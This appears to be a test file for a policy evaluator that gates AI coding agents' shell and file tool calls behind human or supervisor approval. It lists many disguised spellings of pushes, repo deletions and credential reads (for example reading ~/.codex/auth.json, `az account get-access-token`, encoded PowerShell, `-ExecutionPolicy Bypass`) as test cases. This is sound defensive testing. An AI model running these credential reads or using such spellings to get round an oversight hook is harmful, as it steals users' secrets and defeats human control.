// The policy evaluator (the tool-call policy): every default rule, the shell parsing that feeds it, the
// tool-call shapes of each CLI, custom rules and the file's validation.
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { DEFAULT_POLICY, GLOB_LIMITS, wildMatch, defaultPolicyPath, evaluate, hookReason, hookVerdict, loadPolicy, normalizeAction, validatePolicy, writeDefaultPolicy } from "../dist/policy/evaluate.js";
import { analyzeShell, canonical, normalizePath, programOf, shellCommands, tokenize } from "../dist/policy/shell-parse.js";

const shell = (command, cli = "claude") => evaluate(DEFAULT_POLICY, { cli, tool: "Bash", input: { command } });

test("shell lines split on separators outside quotes and unwrap bash, pwsh and cmd", () => {
  assert.deepEqual(shellCommands("git status && git push origin feat"), ["git status", "git push origin feat"]);
  assert.deepEqual(shellCommands('echo "a && b"; ls | wc -l'), ['echo "a && b"', "echo a && b", "ls", "wc -l"]);
  assert.deepEqual(shellCommands("npm test 2>&1 | tee log"), ["npm test 2>&1", "tee log"], "2>&1 is a redirection, not a separator");
  assert.ok(shellCommands('bash -c "cd x && git push --force origin main"').includes("git push --force origin main"));
  assert.ok(shellCommands("pwsh -NoProfile -Command 'gh repo delete me/x --yes'").includes("gh repo delete me/x --yes"));
  assert.ok(shellCommands('cmd /c "gh pr merge 3 --admin"').includes("gh pr merge 3 --admin"));
  assert.ok(shellCommands('"C:\\Program Files\\PowerShell\\7\\pwsh.exe" -Command "git push origin x"').includes("git push origin x"));
  assert.equal(programOf('"C:\\tools\\az.cmd" account show'), "az");
});

// Review of PR #10, F1: every spelling of a guarded command an agent produces. One row each: [tool, input, rule].
const PS = (command) => ["PowerShell", { command }];
const BASH = (command) => ["Bash", { command }];
const SPELLINGS = [
  [...BASH("git -C /repo push origin main"), "git-push"],
  [...BASH("git -c core.x=y push origin feat"), "git-push"],
  [...BASH("git --git-dir=/r/.git --work-tree /r push origin feat"), "git-push"],
  [...BASH("git --no-pager push origin feat"), "git-push"],
  [...BASH("git.exe push origin feat"), "git-push"],
  [...BASH("/usr/bin/git push origin feat"), "git-push"],
  [...BASH('"C:\\Program Files\\Git\\cmd\\git.exe" push origin feat'), "git-push"],
  [...BASH("GIT_TRACE=0 git push origin feat"), "git-push"],
  [...BASH("env GIT_TRACE=1 git push origin feat"), "git-push"],
  [...BASH("sudo -u me git push origin feat"), "git-push"],
  [...BASH("echo hi & git push origin feat"), "git-push"],
  [...BASH("echo hi && git push origin feat"), "git-push"],
  [...BASH("echo hi; git push origin feat"), "git-push"],
  [...BASH("echo hi || git push origin feat"), "git-push"],
  [...BASH("echo hi | git push origin feat"), "git-push"],
  [...BASH("echo hi\ngit push origin feat"), "git-push"],
  [...BASH("(git push origin feat)"), "git-push"],
  [...BASH("{ git push origin feat; }"), "git-push"],
  [...BASH("echo $(git push origin feat)"), "git-push"],
  [...BASH("echo `git push origin feat`"), "git-push"],
  [...BASH("bash -c 'git push origin feat'"), "git-push"],
  [...BASH("bash -lc 'git push origin feat'"), "git-push"],
  [...BASH("bash -l -c 'git push origin feat'"), "git-push"],
  [...BASH("sh -ic 'git push origin feat'"), "git-push"],
  [...BASH("/bin/zsh -c \"cd /r && git push origin feat\""), "git-push"],
  [...BASH('powershell.exe -NoLogo -Command "git push origin feat"'), "git-push"],
  [...BASH('powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command "git push origin feat"'), "git-push"],
  [...BASH('pwsh -nop -c "git push origin feat"'), "git-push"],
  [...BASH('pwsh -NoLogo -Command "& git push origin feat"'), "git-push"],
  [...BASH(`pwsh -EncodedCommand ${Buffer.from("git push origin feat", "utf16le").toString("base64")}`), "git-push"],
  [...BASH('powershell "git push origin feat"'), "git-push"],
  [...BASH("cmd /d /c git push origin feat"), "git-push"],
  [...BASH('cmd /s /c "git push origin feat"'), "git-push"],
  [...BASH('cmd.exe /c"git push origin feat"'), "git-push"],
  [...BASH("cmd /q /d /k git push origin feat"), "git-push"],
  [...BASH("bash -c \"pwsh -Command 'cmd /c git push origin feat'\""), "git-push"],
  [...BASH('wsl -e git push origin feat'), "git-push"],
  [...PS("& git push origin feat"), "git-push"],
  [...PS('& "C:\\Program Files\\Git\\cmd\\git.exe" push origin feat'), "git-push"],
  [...PS('iex "git push origin feat"'), "git-push"],
  [...PS('Invoke-Expression "git push origin feat"'), "git-push"],
  [...BASH("git push -fu origin main"), "force-push-default"],
  [...BASH("git push -uf origin main"), "force-push-default"],
  [...BASH("git -C /r push origin HEAD:refs/heads/main --force"), "force-push-default"],
  [...BASH("git.exe -C C:/r push --force origin main"), "force-push-default"],
  [...BASH("bash -lc 'git push --force origin main'"), "force-push-default"],
  [...BASH("gh -R me/x pr merge 4"), "pr-merge"],
  [...BASH("gh.exe pr merge 4 --admin"), "admin-merge"],
  [...BASH("GH_TOKEN=x gh repo delete me/x --yes"), "repo-delete"],
  [...BASH("cd ~/.codex && cat auth.json"), "secrets"],
  [...BASH("cd ~/.codex; cat ./auth.json"), "secrets"],
  [...PS("Set-Location $env:USERPROFILE\\.codex; Get-Content auth.json"), "secrets"],
  [...PS("pushd %USERPROFILE%\\.claude-second & type .credentials.json"), "secrets"],
  [...BASH("cd ~ && cat .azure/msal_token_cache.json"), "secrets"],
  [...BASH("cat $CODEX_HOME/auth.json"), "secrets"],
  [...BASH("ls ~/.codex"), "secrets"],
  [...BASH("az.cmd account get-access-token"), "secrets-token"],
  [...BASH("pwsh -c 'az account get-access-token'"), "secrets-token"],
  ["Grep", { path: "C:/Users/x/.codex", pattern: "token" }, "secrets"],
  ["Grep", { path: "C:\\Users\\x\\.claude", pattern: "token" }, "secrets"],
  ["Glob", { pattern: "~/.codex/**" }, "secrets"],
  ["Read", { file_path: "C:/Users/x/.codex/auth.json" }, "secrets"],
  ["Read", { file_path: "/home/x/.azure/azureProfile.json" }, "secrets"],
  // Re-review R1: shell keywords and more wrappers.
  [...BASH("if true; then git push origin feat; fi"), "git-push"],
  [...BASH("if git push origin feat; then echo ok; fi"), "git-push"],
  [...BASH("if false; then echo a; elif true; then git push origin feat; fi"), "git-push"],
  [...BASH("if false; then echo a; else git push origin feat; fi"), "git-push"],
  [...BASH("for b in feat; do git push origin $b; done"), "git-push"],
  [...BASH("for b in a b\ndo\n  git push origin $b\ndone"), "git-push"],
  [...BASH("while true; do git push origin feat; done"), "git-push"],
  [...BASH("until git push origin feat; do sleep 1; done"), "git-push"],
  [...BASH("case $x in a) git push origin feat;; esac"), "git-push"],
  [...BASH("! git push origin feat"), "git-push"],
  [...BASH('eval "git push origin feat"'), "git-push"],
  [...BASH("eval git push origin feat"), "git-push"],
  [...BASH('echo "$(git push origin feat)"'), "git-push"],
  [...BASH('echo "`git push origin feat`"'), "git-push"],
  [...BASH('x="$(git -C /r push origin feat 2>&1)"'), "git-push"],
  [...BASH('echo "a $(echo b; git push origin feat) c"'), "git-push"],
  [...BASH('powershell -exec bypass -c "git push origin feat"'), "git-push"],
  [...BASH('powershell -ExecutionPolicy Bypass -NoProfile -c "git push origin feat"'), "git-push"],
  [...BASH('pwsh -NoProfile -ex Bypass -Command "git push origin feat"'), "git-push"],
  [...BASH('powershell -executionp unrestricted -nop -WindowStyle Hidden -command "git push origin feat"'), "git-push"],
  [...BASH('powershell.exe -NonInteractive -NoLogo -EP Bypass -C "git push origin feat"'), "git-push"],
  [...BASH('powershell /NoProfile /Command "git push origin feat"'), "git-push"],
  [...PS('Invoke-Expression -Command "git push origin feat"'), "git-push"],
  [...PS("iex -Command 'git push origin feat'"), "git-push"],
  [...BASH("echo origin feat | xargs git push"), "git-push"],
  [...BASH("printf 'feat' | xargs -n 1 -I {} git push origin {}"), "git-push"],
  [...BASH("find . -maxdepth 0 -exec git push origin feat \\;"), "git-push"],
  [...BASH("find . -maxdepth 0 -execdir git push origin feat +"), "git-push"],
  [...PS("Start-Process git -ArgumentList 'push','origin','feat'"), "git-push"],
  [...PS('Start-Process -FilePath git -ArgumentList "push origin feat" -NoNewWindow -Wait'), "git-push"],
  [...PS("saps git 'push origin feat'"), "git-push"],
  [...BASH('cmd /c start "" git push origin feat'), "git-push"],
  [...BASH("cmd /c start /b git push origin feat"), "git-push"],
  [...BASH("env git push origin feat"), "git-push"],
  [...BASH("env -i PATH=/usr/bin git push origin feat"), "git-push"],
  [...BASH("nohup git push origin feat &"), "git-push"],
  [...BASH("time git push origin feat"), "git-push"],
  [...BASH("time -p git push origin feat"), "git-push"],
  [...BASH("bash <<< 'git push origin feat'"), "git-push"],
  [...BASH("bash <<'EOF'\ngit push origin feat\nEOF"), "git-push"],
  [...BASH("pwsh -NoProfile -Command - <<EOF\ngit push origin feat\nEOF"), "git-push"],
  [...BASH("if true; then cat ~/.codex/auth.json; fi"), "secrets"],
  [...BASH('eval "cat ~/.codex/auth.json"'), "secrets"],
  [...BASH('echo "$(cat ~/.codex/auth.json)"'), "secrets"],
  [...BASH("for f in a; do az account get-access-token; done"), "secrets-token"],
  // Re-review R6: other routes to the same actions.
  [...BASH("gh api -X PUT repos/o/r/pulls/5/merge"), "api-merge"],
  [...BASH("gh api --method PUT /repos/o/r/pulls/5/merge -f merge_method=squash"), "api-merge"],
  [...BASH("gh api -X DELETE repos/o/r"), "api-repo-delete"],
  [...BASH("gh api --method=DELETE /repos/o/r"), "api-repo-delete"],
  [...BASH("gh api -X PATCH repos/o/r/git/refs/heads/main -f sha=abc -F force=true"), "api-default-ref"],
  [...BASH("git push origin :main"), "push-default-delete"],
  [...BASH("git push origin :refs/heads/master"), "push-default-delete"],
  [...BASH("git push --delete origin main"), "push-default-delete"],
  [...BASH("git push -d origin master"), "push-default-delete"],
  [...BASH("git push --mirror origin"), "push-mirror"],
  [...BASH("rg access_token ~"), "secrets-home-search"],
  [...BASH("grep -r token $HOME"), "secrets-home-search"],
  [...PS("Select-String -Pattern token -Path $env:USERPROFILE"), "secrets-home-search"],
  ["Grep", { path: "C:/Users/x", pattern: "access_token" }, "secrets-home-search-tool"],
  ["Grep", { path: "~", pattern: "access_token" }, "secrets-home-search-tool"],
  // Follow-up S1: PowerShell assignments, casts and pipelines into Out-Null.
  [...PS("$out = git push origin feat 2>&1"), "git-push"],
  [...PS("$null = git push origin feat"), "git-push"],
  [...PS("$x = & git push origin feat"), "git-push"],
  [...PS("[void](git push origin feat)"), "git-push"],
  [...PS("[void] (git push origin feat)"), "git-push"],
  [...PS("git push origin feat | Out-Null"), "git-push"],
  [...PS("Out-Null -InputObject (git push origin feat)"), "git-push"],
  [...PS("[string]$r = git push origin feat"), "git-push"],
  [...PS("$r += git push origin feat"), "git-push"],
  [...PS("$out=git push origin feat"), "git-push"],
  [...PS("$global:r = git push origin feat"), "git-push"],
  [...PS("$r = (git push origin feat)"), "git-push"],
  [...PS("$r = $(git push origin feat)"), "git-push"],
  [...PS("$r = @(git push origin feat)"), "git-push"],
  [...PS("git push origin feat > $null"), "git-push"],
  // Follow-up S2: redirect targets and xargs input are paths.
  [...BASH("echo x > ~/.codex/auth.json"), "secrets"],
  [...BASH("echo x >> ~/.claude/.credentials.json"), "secrets"],
  [...BASH("echo x 1> ~/.codex/auth.json"), "secrets"],
  [...BASH("echo x >~/.codex/auth.json"), "secrets"],
  [...BASH("echo x 2> ~/.azure/err.log"), "secrets"],
  [...BASH("cat < ~/.codex/auth.json"), "secrets"],
  [...BASH("echo ~/.codex/auth.json | xargs cat"), "secrets"],
  [...BASH("printf '%s' ~/.codex/auth.json | xargs cat"), "secrets"],
  [...BASH("echo x | tee ~/.codex/auth.json"), "secrets"],
  [...PS("Write-Output ~/.codex/auth.json | Get-Content"), "secrets"],
  [...PS("'x' | Set-Content ~/.codex/auth.json"), "secrets"],
  // Follow-up S3: the rarer spellings.
  [...BASH(`echo "it's $(git push origin feat)"`), "git-push"],
  [...BASH("echo \"it's `git push origin feat`\""), "git-push"],
  [...BASH("cat <<'EOF' | bash\ngit push origin feat\nEOF"), "git-push"],
  [...BASH("cat <<EOF | sh\ngit push origin feat\nEOF"), "git-push"],
  [...BASH("cat <<EOF | /usr/bin/bash -s\ngit push origin feat\nEOF"), "git-push"],
  [...PS("Start-Process -FilePath git -ArgumentList @('push','origin','feat')"), "git-push"],
  [...PS("Start-Process -FilePath git -ArgumentList @('push', 'origin', 'feat') -Wait"), "git-push"],
  [...PS("Start-Process git @('push','origin','feat')"), "git-push"],
  [...BASH("ionice -c3 git push origin feat"), "git-push"],
  [...BASH("ionice -c 3 -n 7 git push origin feat"), "git-push"],
  [...BASH("watch -n 5 git push origin feat"), "git-push"],
  [...BASH("parallel git push origin ::: a b"), "git-push"],
  [...BASH("parallel -j 2 git push origin ::: a b"), "git-push"],
  [...BASH("grep -r token /home"), "secrets-home-search"],
  [...BASH("rg access_token C:/Users"), "secrets-home-search"],
  ["Grep", { path: "C:/Users", pattern: "access_token" }, "secrets-home-search-tool"],
  ["Grep", { path: "C:\\Users\\", pattern: "access_token" }, "secrets-home-search-tool"],
  [...BASH("gh api -X DELETE https://api.github.com/repos/o/r"), "api-repo-delete"],
  [...BASH("gh api --method DELETE https://ghe.example.com/api/v3/repos/o/r"), "api-repo-delete"],
  // Review of PR #15, T5: the remaining spellings.
  [...BASH('echo "a \\" it\'s $(git push origin feat)"'), "git-push"],
  [...PS("$a.b = git push origin feat"), "git-push"],
  [...PS("$a[0] = git push origin feat"), "git-push"],
  [...PS("$a.b.c=git push origin feat"), "git-push"],
  [...BASH("findstr /s token C:\\Users\\example\\*"), "secrets-home-search"],
  [...BASH("findstr /s token C:\\Users\\example\\*.*"), "secrets-home-search"],
  ["Grep", { path: "C:/Users/example/*", pattern: "token" }, "secrets-home-search-tool"],
  // Review of PR #15, T2: the hub's own credentials.
  [...BASH("echo '{}' > ~/.agent-hub/owned/0123456789abcdef0123456789abcdef.json"), "hub-secrets"],
  [...BASH("cat ~/.agent-hub/daemon.token"), "hub-secrets"],
  [...PS("Get-Content $env:USERPROFILE\\.agent-hub\\daemon.token"), "hub-secrets"],
  [...BASH("cp x.json ~/.agent-hub/owned/"), "hub-secrets"],
  ["Write", { file_path: "C:/Users/x/.agent-hub/owned/abc.json", content: "{}" }, "hub-secrets"],
  ["Read", { file_path: "/home/x/.agent-hub/approvals.token" }, "hub-secrets"],
  // Re-review of PR #15, V2: unquoted ${HOME} (the braces were taken for separators), findstr /s into the folder.
  [...BASH("cat ${HOME}/.agent-hub/daemon.token"), "hub-secrets"],
  [...BASH("cat ${HOME}/.codex/auth.json"), "secrets"],
  [...BASH("echo x > ${HOME}/.agent-hub/owned/a.json"), "hub-secrets"],
  [...BASH("findstr /s tok C:\\Users\\example\\.agent-hub\\*"), "hub-secrets"],
  [...BASH("findstr /s tok C:\\Users\\example\\.agent-hub\\*.*"), "hub-secrets"],
  [...BASH("findstr /s tok ~/.agent-hub/*"), "hub-secrets"],
  // V5: indirect reads of a credential path.
  [...BASH("echo ~/.codex/auth.json | xargs -I{} cat {}"), "secrets"],
  [...BASH("echo ~/.codex/auth.json | xargs -I {} cat {}"), "secrets"],
  [...BASH("echo ~/.codex/auth.json | xargs sed -n p"), "secrets"],
  [...BASH("echo ~/.codex/auth.json | xargs awk 1"), "secrets"],
  [...BASH("echo ~/.codex/auth.json | xargs grep ."), "secrets"],
  [...BASH("echo ~/.codex/auth.json | xargs base64"), "secrets"],
  [...BASH("echo ~/.codex/auth.json | xargs -n1 xxd"), "secrets"],
  [...PS("echo ~/.codex/auth.json | ForEach-Object { gc $_ }"), "secrets"],
  [...PS("Write-Output ~/.codex/auth.json | % { Get-Content $_ }"), "secrets"],
  [...PS("echo ~/.codex/auth.json | ForEach-Object { Get-Content $_ }"), "secrets"],
  [...BASH('echo ~/.codex/auth.json | while read f; do cat "$f"; done'), "secrets"],
  [...BASH("printf '%s\\n' ~/.agent-hub/daemon.token | xargs -I{} cat {}"), "hub-secrets"],
  // V6: more push assignment targets.
  [...PS("($a).b = git push origin feat"), "git-push"],
  [...PS("${a}.b = git push origin feat"), "git-push"],
  [...PS("($a)[0] = git push origin feat"), "git-push"],
  [...PS("($a).b.c=git push origin feat"), "git-push"],
  [...PS("${a} = git push origin feat"), "git-push"],
];

test("F1: every listed spelling of a guarded command is caught (one row each)", () => {
  for (const [tool, input, rule] of SPELLINGS) {
    const d = evaluate(DEFAULT_POLICY, { cli: "claude", tool, input });
    assert.equal(d.rule, rule, `${tool} ${JSON.stringify(input)} -> ${d.rule}`);
  }
  // The same through Codex's exec_command, agy's run_command and a hub-started agent's execute call.
  for (const [tool, input, rule] of SPELLINGS.filter(([t]) => t === "Bash" || t === "PowerShell")) {
    assert.equal(evaluate(DEFAULT_POLICY, { cli: "codex", tool: "exec_command", input: { cmd: input.command } }).rule, rule, `codex ${input.command}`);
    assert.equal(evaluate(DEFAULT_POLICY, { cli: "agy", tool: "run_command", input: { CommandLine: input.command } }).rule, rule, `agy ${input.command}`);
    assert.equal(evaluate(DEFAULT_POLICY, { cli: "acp", tool: "run", kind: "execute", input: { command: input.command } }).rule, rule, `acp ${input.command}`);
  }
});

test("F1, F7: what stays allowed: a project's own .azure (azd) and .claude, mentions, other programs", () => {
  for (const [tool, input] of [
    BASH("cat C:/repo/.azure/dev/config.json"),
    BASH("ls ./.azure"),
    BASH('rg "/.azure" src'),
    BASH("cat .azure/dev/.env"),
    BASH("cat src/auth.json"),
    BASH("ls .claude"),
    BASH("cat .claude/settings.json"),
    BASH("echo git push"),
    BASH("git log --oneline -5"),
    BASH("git status && git diff"),
    BASH("mygit push"),
    BASH("npm test 2>&1 | tail -5"),
    // Re-review R5: data, not commands. Heredoc bodies read by a non-shell, commit messages, PR text, echo.
    BASH("cat > notes.md <<'EOF'\ngit push --force origin main\nEOF"),
    BASH("cat <<EOF > notes.md\nnever cat ~/.codex/auth.json\ngh repo delete a/b\nEOF\ngit status"),
    BASH("tee notes.md <<-EOF\n\tgit push origin feat\n\tEOF"),
    BASH('git commit -m "docs: agents never read ~/.codex/auth.json"'),
    BASH('git commit -m "fix: git push docs; explain gh repo delete"'),
    BASH("git commit --message='never cat ~/.azure/config'"),
    BASH('gh pr create --title "x" --body "never run git push --force origin main or read ~/.codex/auth.json"'),
    BASH('echo "see ~/.codex/auth.json"'),
    BASH("rg access_token src"),
    BASH("git pushx origin feat"),
    // Follow-ups: still allowed.
    BASH(`echo "it's fine"`),
    BASH("echo x > notes.txt"),
    BASH("echo x | tee notes.txt"),
    PS("$out = git status"),
    PS("[void](Get-Date)"),
    PS("Start-Process notepad"),
    BASH("rg token src"),
    BASH("cat <<'EOF' > notes.md\nrg token ~\nEOF"),
    // Review of PR #15, T4: a message piped into tee or gh --body-file is data.
    BASH('echo "never cat ~/.codex/auth.json" | tee notes.txt'),
    BASH("echo 'docs: ~/.codex/auth.json is refused' | gh pr comment 5 --body-file -"),
    BASH("printf '%s' 'agents never read ~/.claude/.credentials.json' | gh pr create --body-file -"),
    PS("Write-Output 'see ~/.codex/auth.json' | Out-File notes.txt"),
    BASH("cat ~/.agent-hub/config.json"),
    // V2: hub-secrets is the home folder's .agent-hub, not any folder that has that name; V5: tee and --body-file stay data.
    BASH("ls .agent-hub"),
    BASH("cat docs/.agent-hub/owned/x.md"),
    BASH("ls C:/work/proj/.agent-hub/agents"),
    BASH("rg token ../.agent-hub"),
    BASH("echo 'see ~/.agent-hub/daemon.token' | tee notes.txt"),
    BASH("echo 'see ~/.codex/auth.json' | gh pr comment 5 --body-file -"),
    BASH("echo origin | xargs git status"),
    BASH("echo hello | sed s/h/j/"),
    PS("'a','b' | ForEach-Object { Write-Output $_ }"),
    PS("${a}.b = git status"),
    PS("($a).b = 1"),
    ["Read", { file_path: "C:/repo/.azure/dev/config.json" }],
    ["Grep", { path: "C:/repo/.claude", pattern: "x" }],
  ]) {
    const d = evaluate(DEFAULT_POLICY, { cli: "claude", tool, input });
    assert.equal(d.decision, "allow", `${tool} ${JSON.stringify(input)} -> ${d.rule}`);
  }
  // A session whose folder is the repo, reading the repo's .azure: allowed; one whose folder is the home: refused.
  assert.equal(evaluate(DEFAULT_POLICY, { cli: "claude", tool: "Bash", input: { command: "cat .azure/x" }, cwd: "C:/repo" }).decision, "allow");
  assert.equal(evaluate(DEFAULT_POLICY, { cli: "claude", tool: "Bash", input: { command: "cat .azure/x" }, cwd: "C:/Users/x" }).rule, "secrets");
  assert.equal(evaluate(DEFAULT_POLICY, { cli: "codex", tool: "exec_command", input: { cmd: "cat auth.json", workdir: "C:/Users/x/.codex" } }).rule, "secrets");
  assert.equal(evaluate(DEFAULT_POLICY, { cli: "claude", tool: "Read", input: { file_path: "auth.json" }, cwd: "/home/x/.codex" }).rule, "secrets");
  // Follow-up S3: a search of "." is a search of the session's folder; the home folder is refused, a repo is not.
  assert.equal(evaluate(DEFAULT_POLICY, { cli: "claude", tool: "Bash", input: { command: "rg access_token ." }, cwd: "C:/Users/x" }).rule, "secrets-home-search");
  assert.equal(evaluate(DEFAULT_POLICY, { cli: "codex", tool: "exec_command", input: { cmd: "rg access_token .", workdir: "/home/x" } }).rule, "secrets-home-search");
  assert.equal(evaluate(DEFAULT_POLICY, { cli: "claude", tool: "Grep", input: { path: ".", pattern: "access_token" }, cwd: "C:/Users/x" }).rule, "secrets-home-search-tool");
  assert.equal(evaluate(DEFAULT_POLICY, { cli: "claude", tool: "Bash", input: { command: "rg access_token ." }, cwd: "C:/repo" }).decision, "allow");
  // Review of PR #15, T5: `..` is resolved, so a search one level up from a project in the home folder is a home search.
  assert.equal(evaluate(DEFAULT_POLICY, { cli: "claude", tool: "Bash", input: { command: "rg access_token .." }, cwd: "C:/Users/x/proj" }).rule, "secrets-home-search");
  assert.equal(evaluate(DEFAULT_POLICY, { cli: "codex", tool: "exec_command", input: { cmd: "rg access_token ../..", workdir: "/home/x/a/b" } }).rule, "secrets-home-search");
  assert.equal(evaluate(DEFAULT_POLICY, { cli: "claude", tool: "Grep", input: { path: "..", pattern: "t" }, cwd: "C:/Users/x/proj" }).rule, "secrets-home-search-tool");
  assert.equal(evaluate(DEFAULT_POLICY, { cli: "claude", tool: "Bash", input: { command: "rg access_token .." }, cwd: "C:/repo/sub" }).decision, "allow");
  assert.equal(evaluate(DEFAULT_POLICY, { cli: "claude", tool: "Bash", input: { command: "cat ../.codex/auth.json" }, cwd: "C:/Users/x/proj" }).rule, "secrets");
});

test("hub-started Codex: codex-acp's command approvals carry no kind and are still read (live finding, PR #15 round 2)", () => {
  const codexAcp = (command) => ({ cli: "acp", tool: command, kind: undefined, input: { command: `"C:\\Program Files\\PowerShell\\7\\pwsh.exe" -Command '${command}'`, cwd: "C:\\w" } });
  assert.equal(evaluate(DEFAULT_POLICY, codexAcp("git push origin feat")).rule, "git-push");
  assert.equal(evaluate(DEFAULT_POLICY, codexAcp("cat ~/.codex/auth.json")).rule, "secrets");
  assert.equal(evaluate(DEFAULT_POLICY, codexAcp("git status")).decision, "allow");
  assert.equal(evaluate(DEFAULT_POLICY, { cli: "acp", tool: "git push origin feat", kind: "other", input: { command: ["C:\\Program Files\\Git\\bin\\git.exe", "push", "origin", "feat"] } }).rule, "git-push");
  // a request with no command (an MCP call, a fetch) is not read as one
  assert.equal(evaluate(DEFAULT_POLICY, { cli: "acp", tool: "fetch", kind: "fetch", input: { url: "https://x" } }).decision, "allow");
});

test("normalizePath resolves . and .. without climbing past the root", () => {
  assert.equal(normalizePath("C:/Users/x/proj/.."), "C:/Users/x");
  assert.equal(normalizePath("~/a/./b/../c"), "~/a/c");
  assert.equal(normalizePath("/home/x/a/../.."), "/home");
  assert.equal(normalizePath("C:\\Users\\x\\..\\..\\.."), "C:");
  assert.equal(normalizePath("~/.."), "~");
});

test("the parser's pieces: tokens, canonical forms, cd tracking", () => {
  assert.deepEqual(tokenize(`git commit -m "a b" 'c d'`), ["git", "commit", "-m", "a b", "c d"]);
  assert.equal(canonical(tokenize("GIT_TRACE=0 sudo -u me /usr/bin/git.exe -C /r -c a=b push")).text, "git push");
  assert.equal(canonical(tokenize("& git push")).text, "git push");
  assert.equal(programOf("/usr/bin/git push"), "git");
  const a = analyzeShell("cd ~/.codex && cat auth.json");
  assert.ok(a.paths.includes("~/.codex/auth.json"), JSON.stringify(a));
});

test("follow-up S5: the credential rules fail closed, the others do not", () => {
  const closed = DEFAULT_POLICY.rules.filter((r) => r.fail_closed).map((r) => r.id).sort();
  assert.deepEqual(closed, ["hub-secrets", "secrets", "secrets-home-search", "secrets-home-search-tool", "secrets-token"]);
  assert.equal(evaluate(DEFAULT_POLICY, { cli: "claude", tool: "Bash", input: { command: "cat ~/.codex/auth.json" } }).fail_closed, true);
  assert.equal(evaluate(DEFAULT_POLICY, { cli: "claude", tool: "Bash", input: { command: "git push origin x" } }).fail_closed, false);
});

test("F3: approval classes are deny for Codex with what to do instead, ask elsewhere", () => {
  const d = evaluate(DEFAULT_POLICY, { cli: "codex", tool: "Bash", input: { command: "gh repo delete a/b" } });
  assert.equal(hookVerdict(d, "codex"), "deny");
  assert.equal(hookVerdict(d, "claude"), "ask");
  assert.equal(hookVerdict(d, "agy"), "ask");
  assert.match(hookReason(d, "codex"), /needs approval by a person, and a Codex hook cannot ask, so the hub refuses it in this hand-started session.*run the command yourself.*agent_permission/);
  // Re-review R2: a hub-started Codex is left to the hub's ACP path, which parks the call; the message says so.
  assert.equal(hookVerdict(d, "codex", true), "allow");
  assert.match(hookReason(d, "codex", true), /the hub that started this agent parks the call/);
  assert.doesNotMatch(hookReason(d, "codex", true), /hub-started agent/);
  assert.equal(hookVerdict(evaluate(DEFAULT_POLICY, { cli: "codex", tool: "Bash", input: { command: "az account get-access-token" } }), "codex", true), "deny", "refuse is still deny");
  const sup = evaluate(DEFAULT_POLICY, { cli: "codex", tool: "Bash", input: { command: "git push origin x" } });
  assert.match(hookReason(sup, "codex"), /a supervisor/);
  assert.equal(hookReason(sup, "claude"), sup.reason);
  const refuse = evaluate(DEFAULT_POLICY, { cli: "codex", tool: "Bash", input: { command: "az account get-access-token" } });
  assert.equal(hookReason(refuse, "codex"), refuse.reason);
});

test("default rule secrets: credential reads are refused through the shell, Read and Edit", () => {
  for (const c of ["az account get-access-token", "cat ~/.azure/msal_token_cache.json", "type C:\\Users\\x\\.codex\\auth.json", "cat ~/.claude-second/.credentials.json", 'bash -c "az account get-access-token --query accessToken"']) {
    const d = shell(c);
    assert.equal(d.decision, "refuse", c);
    assert.equal(d.rule, /get-access-token/.test(c) ? "secrets-token" : "secrets");
    assert.equal(hookVerdict(d), "deny");
  }
  assert.equal(evaluate(DEFAULT_POLICY, { cli: "claude", tool: "Read", input: { file_path: "C:/Users/x/.azure/config" } }).rule, "secrets");
  assert.equal(evaluate(DEFAULT_POLICY, { cli: "codex", tool: "apply_patch", input: { command: "*** Begin Patch\n*** Update File: /home/x/.codex/auth.json\n" } }).rule, "secrets");
  // Not a credential: a project's own auth.json, and az reads.
  assert.equal(shell("cat src/auth.json").decision, "allow");
  assert.equal(shell("az account show").decision, "allow");
});

test("default rules needing a human: admin merge, force push to a default branch, repo delete, Linear deletes", () => {
  assert.equal(shell("gh pr merge 12 --squash --admin").rule, "admin-merge");
  for (const c of ["git push --force origin main", "git push -f origin master", "git push origin +main", "git push --force-with-lease origin HEAD:main", "cd repo && git push --force origin main"]) {
    assert.equal(shell(c).rule, "force-push-default", c);
  }
  assert.equal(shell("gh repo delete me/x --yes").rule, "repo-delete");
  const linear = evaluate(DEFAULT_POLICY, { cli: "claude", tool: "mcp__claude_ai_Linear__delete_comment", input: { id: "c1" } });
  assert.equal(linear.rule, "linear-delete");
  assert.equal(linear.decision, "needs_human");
  assert.equal(hookVerdict(linear), "ask");
  // A force push to a branch that only contains "main" is a supervisor push, not a default-branch one.
  assert.equal(shell("git push --force origin feature/main-fix").rule, "git-push");
});

test("default rules needing a supervisor: pr merge and git push; everything else is allowed", () => {
  assert.equal(shell("gh pr merge 12 --squash").decision, "needs_supervisor");
  assert.equal(shell("git push origin feat/x").rule, "git-push");
  assert.equal(hookVerdict(shell("git push origin feat/x")), "ask");
  for (const c of ["git status", "npm test", "echo git push", "gh pr view 3"]) assert.equal(shell(c).decision, "allow", c);
  const d = evaluate(DEFAULT_POLICY, { cli: "claude", tool: "Edit", input: { file_path: "src/a.ts" } });
  assert.deepEqual([d.decision, d.rule], ["allow", null]);
  assert.equal(hookVerdict(d), "allow");
});

test("each CLI's tool names normalise to one shape", () => {
  assert.deepEqual(normalizeAction({ cli: "claude", tool: "PowerShell", input: { command: "git push" } }).kind, "shell");
  assert.equal(normalizeAction({ cli: "codex", tool: "Bash", input: { command: ["git", "push", "origin", "x"] } }).commands[0], "git push origin x");
  assert.deepEqual(normalizeAction({ cli: "codex", tool: "apply_patch", input: { command: "*** Begin Patch\n*** Add File: a.txt\n" } }).paths, ["a.txt"]);
  assert.deepEqual(normalizeAction({ cli: "codex", tool: "mcp__linear__delete_issue", input: {} }).mcp, { server: "linear", tool: "delete_issue" });
  const agy = normalizeAction({ cli: "agy", tool: "run_command", input: { CommandLine: "git push origin x", Cwd: "C:/w" } });
  assert.deepEqual([agy.kind, agy.commands[0]], ["shell", "git push origin x"]);
  assert.deepEqual(normalizeAction({ cli: "agy", tool: "call_mcp_tool", input: { ServerName: "linear", ToolName: "delete_comment" } }).mcp, { server: "linear", tool: "delete_comment" });
  assert.equal(normalizeAction({ cli: "agy", tool: "write_to_file", input: { TargetFile: "C:/w/a.txt" } }).kind, "edit");
  assert.equal(normalizeAction({ cli: "agy", tool: "view_file", input: { AbsolutePath: "C:/w/a.txt" } }).kind, "read");
  const acp = normalizeAction({ cli: "acp", tool: "Run git push", kind: "execute", input: { command: ["pwsh", "-Command", "git push origin x"] } });
  assert.deepEqual([acp.kind, acp.commands[0]], ["shell", "git push origin x"]);
